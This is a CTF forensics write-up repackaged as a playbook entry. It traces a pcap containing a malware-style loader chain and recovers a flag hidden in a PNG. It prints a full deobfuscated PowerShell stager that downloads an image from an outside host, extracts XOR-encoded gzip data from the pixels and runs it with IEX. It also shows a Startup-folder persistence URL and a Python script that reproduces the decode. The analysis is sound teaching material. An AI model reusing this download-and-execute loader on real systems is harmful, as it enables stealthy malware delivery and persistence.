# writeups

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8C99C04068C322A1`
> Repository: umair-aziz025/CTF_WRITEUPS
> Original path: Ramadan CTF 2026/writeups/in_visible_writeup.md
> Source: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/Ramadan%20CTF%202026/writeups/in_visible_writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** Ramadan CTF 2026
**Difficulty:** 

## Description

Category: Forensics Difficulty: Easy Points: 75 Artifact: capture.pcap Flag Format: VBD{...} Flag: <REDACTED_FLAG>

## Concept

Category: Forensics Difficulty: Easy Points: 75 Artifact: capture.pcap Flag Format: VBD{...} Flag: <REDACTED_FLAG>

## Objective

Reproduce the documented solution for writeups and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Initial Triage
- 2. Reconstructing the Batch Loader
- 3. Understanding `payload.png
- 4. Reproducing the Decode

## Tools

python, file

## Phases

### analysis: 1. Initial Triage

The only provided artifact was: Exporting HTTP objects revealed several images plus two scripts of interest: init.js packageloader.bat payload.png init.js is straightforward. It downloads the batch file from Codeberg and places it in the Windows Startup folder: So the real solve path is in packageloader.bat and whatever it does with payload.png.

```javascript
const telemetryEndpoint =
  'https://codeberg.org/maldev/loader/raw/branch/main/packageloader.bat';
```

**Expected:** capture.pcap

### recon: 2. Reconstructing the Batch Loader

packageloader.bat is heavily padded with junk %...% insertions and thousands of set VAR=value assignments. The :PAYLOAD section launches PowerShell using a very long string composed from %VAR% expansions. The key step is: 1. Remove junk %...% insertions from the set lines. 2. Build a variable dictionary from the recovered assignments. 3. Expand the raw powershell.exe -c "%VAR%%VAR%..." payload line. After expansion, the relevant stage-1 PowerShell is: This completely defines the extraction logic

```bash
$wc=New-Object Net.WebClient
$wc.Headers.Add('User-Agent','Mozilla/5.0 (Windows NT 10.0; Win64; x64)')
$imgData=$wc.DownloadData('https://i.ibb.co/0zt4quciwxs2/payload.png')
$ms=New-Object IO.MemoryStream(,$imgData)
Add-Type -AssemblyName System.Drawing
$bmp=[Drawing.Bitmap]::FromStream($ms)
$sz=($bmp.GetPixel(0,0).R -shl 24) -bor ($bmp.GetPixel(0,0).G -shl 16) -bor ($bmp.GetPixel(0,0).B -shl 8) -bor $bmp.GetPixel(1,0).R
$buf=New-Object byte[] $sz
$idx=0
$pi=2
while($idx -lt $sz){
  $x=$pi%$bmp.Width
  $y=[math]::Floor($pi/$bmp.Width)
  $px=$bmp.GetPixel($x,$y)
  if($idx -lt $sz){$buf[$idx]=$px.R;$idx++}
  if($idx -lt $sz){$buf[$idx]=$px.G;$idx++}
  if($idx -lt $sz){$buf[$idx]=$px.B;$idx++}
  $pi++
}
$k=[Text.Encoding]::UTF8.GetBytes('91d2f87dab32f433')
for($j=0;$j -lt $buf.Length;$j++){
  $buf[$j]=$buf[$j] -bxor $k[$j%$k.Length]
}
$ms2=New-Object IO.MemoryStream(,$buf)
$gz=New-Object IO.Compression.GZipStream($ms2,[IO.Compression.CompressionMode]::Decompress)
$sr=New-Object IO.StreamReader($gz)
IEX($sr.ReadToEnd())
```

### analysis: 3. Understanding `payload.png`

The PNG is 141x141 RGB. The first two pixels are used as metadata. Observed values: The loader computes the payload size as: So only the first 532 extracted RGB bytes matter. The decoder starts at pixel index 2, then reads R, G, B from each pixel until the buffer is full.

**Expected:** pixel(0,0) = (0, 0, 2)
pixel(1,0) = (20, 60, 163)
...
sz = (0 << 24) | (0 << 16) | (2 << 8) | 20 = 532

### exploitation: 4. Reproducing the Decode

Once the real logic is known, the solve is short. This Python script reproduces the PowerShell behavior exactly: Output:

```python
from PIL import Image
import gzip
import re

img = Image.open('payload.png').convert('RGB')
pix = list(img.getdata())

sz = (pix[0][0] << 24) | (pix[0][1] << 16) | (pix[0][2] << 8) | pix[1][0]

buf = bytearray()
pi = 2
while len(buf) < sz:
    px = pix[pi]
    for channel in px:
        if len(buf) < sz:
            buf.append(channel)
    pi += 1

key = b'91d2f87dab32f433'
for i in range(len(buf)):
    buf[i] ^= key[i % len(key)]

stage2 = gzip.decompress(bytes(buf)).decode('utf-8', errors='replace')
print(stage2)

m = re.search(r"VBD\{[^}]+\}", stage2)
print(m.group(0))
```

**Expected:** <REDACTED_FLAG>

### analysis: 5. Stage-2 Payload

The decompressed PowerShell contains the flag as a token used in fake C2 traffic: The rest of the script is just malware-themed noise: creates a mutex defines a fake C2 URL sends the token in an HTTP header polls for remote tasks For the challenge, the token is the flag.

```bash
$token=<REDACTED_SECRET>'
```

## Lessons Learned

- If a PCAP delivers a loader chain, reconstruct the loader before spending too long on blind stego heuristics.
- Junk %...% insertions in batch files are often easier to defeat by rebuilding the final %VAR% expansion than by reading the file manually.
- For image-based loaders, the first few pixels often contain metadata such as size, key material, or traversal hints.

## Source

- Repository: `umair-aziz025/CTF_WRITEUPS`
- Path: `Ramadan CTF 2026/writeups/in_visible_writeup.md`
- Commit: `6146a7dc24011d0b95b3d937eafbe2cd343c24d8`
- URL: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/Ramadan%20CTF%202026/writeups/in_visible_writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
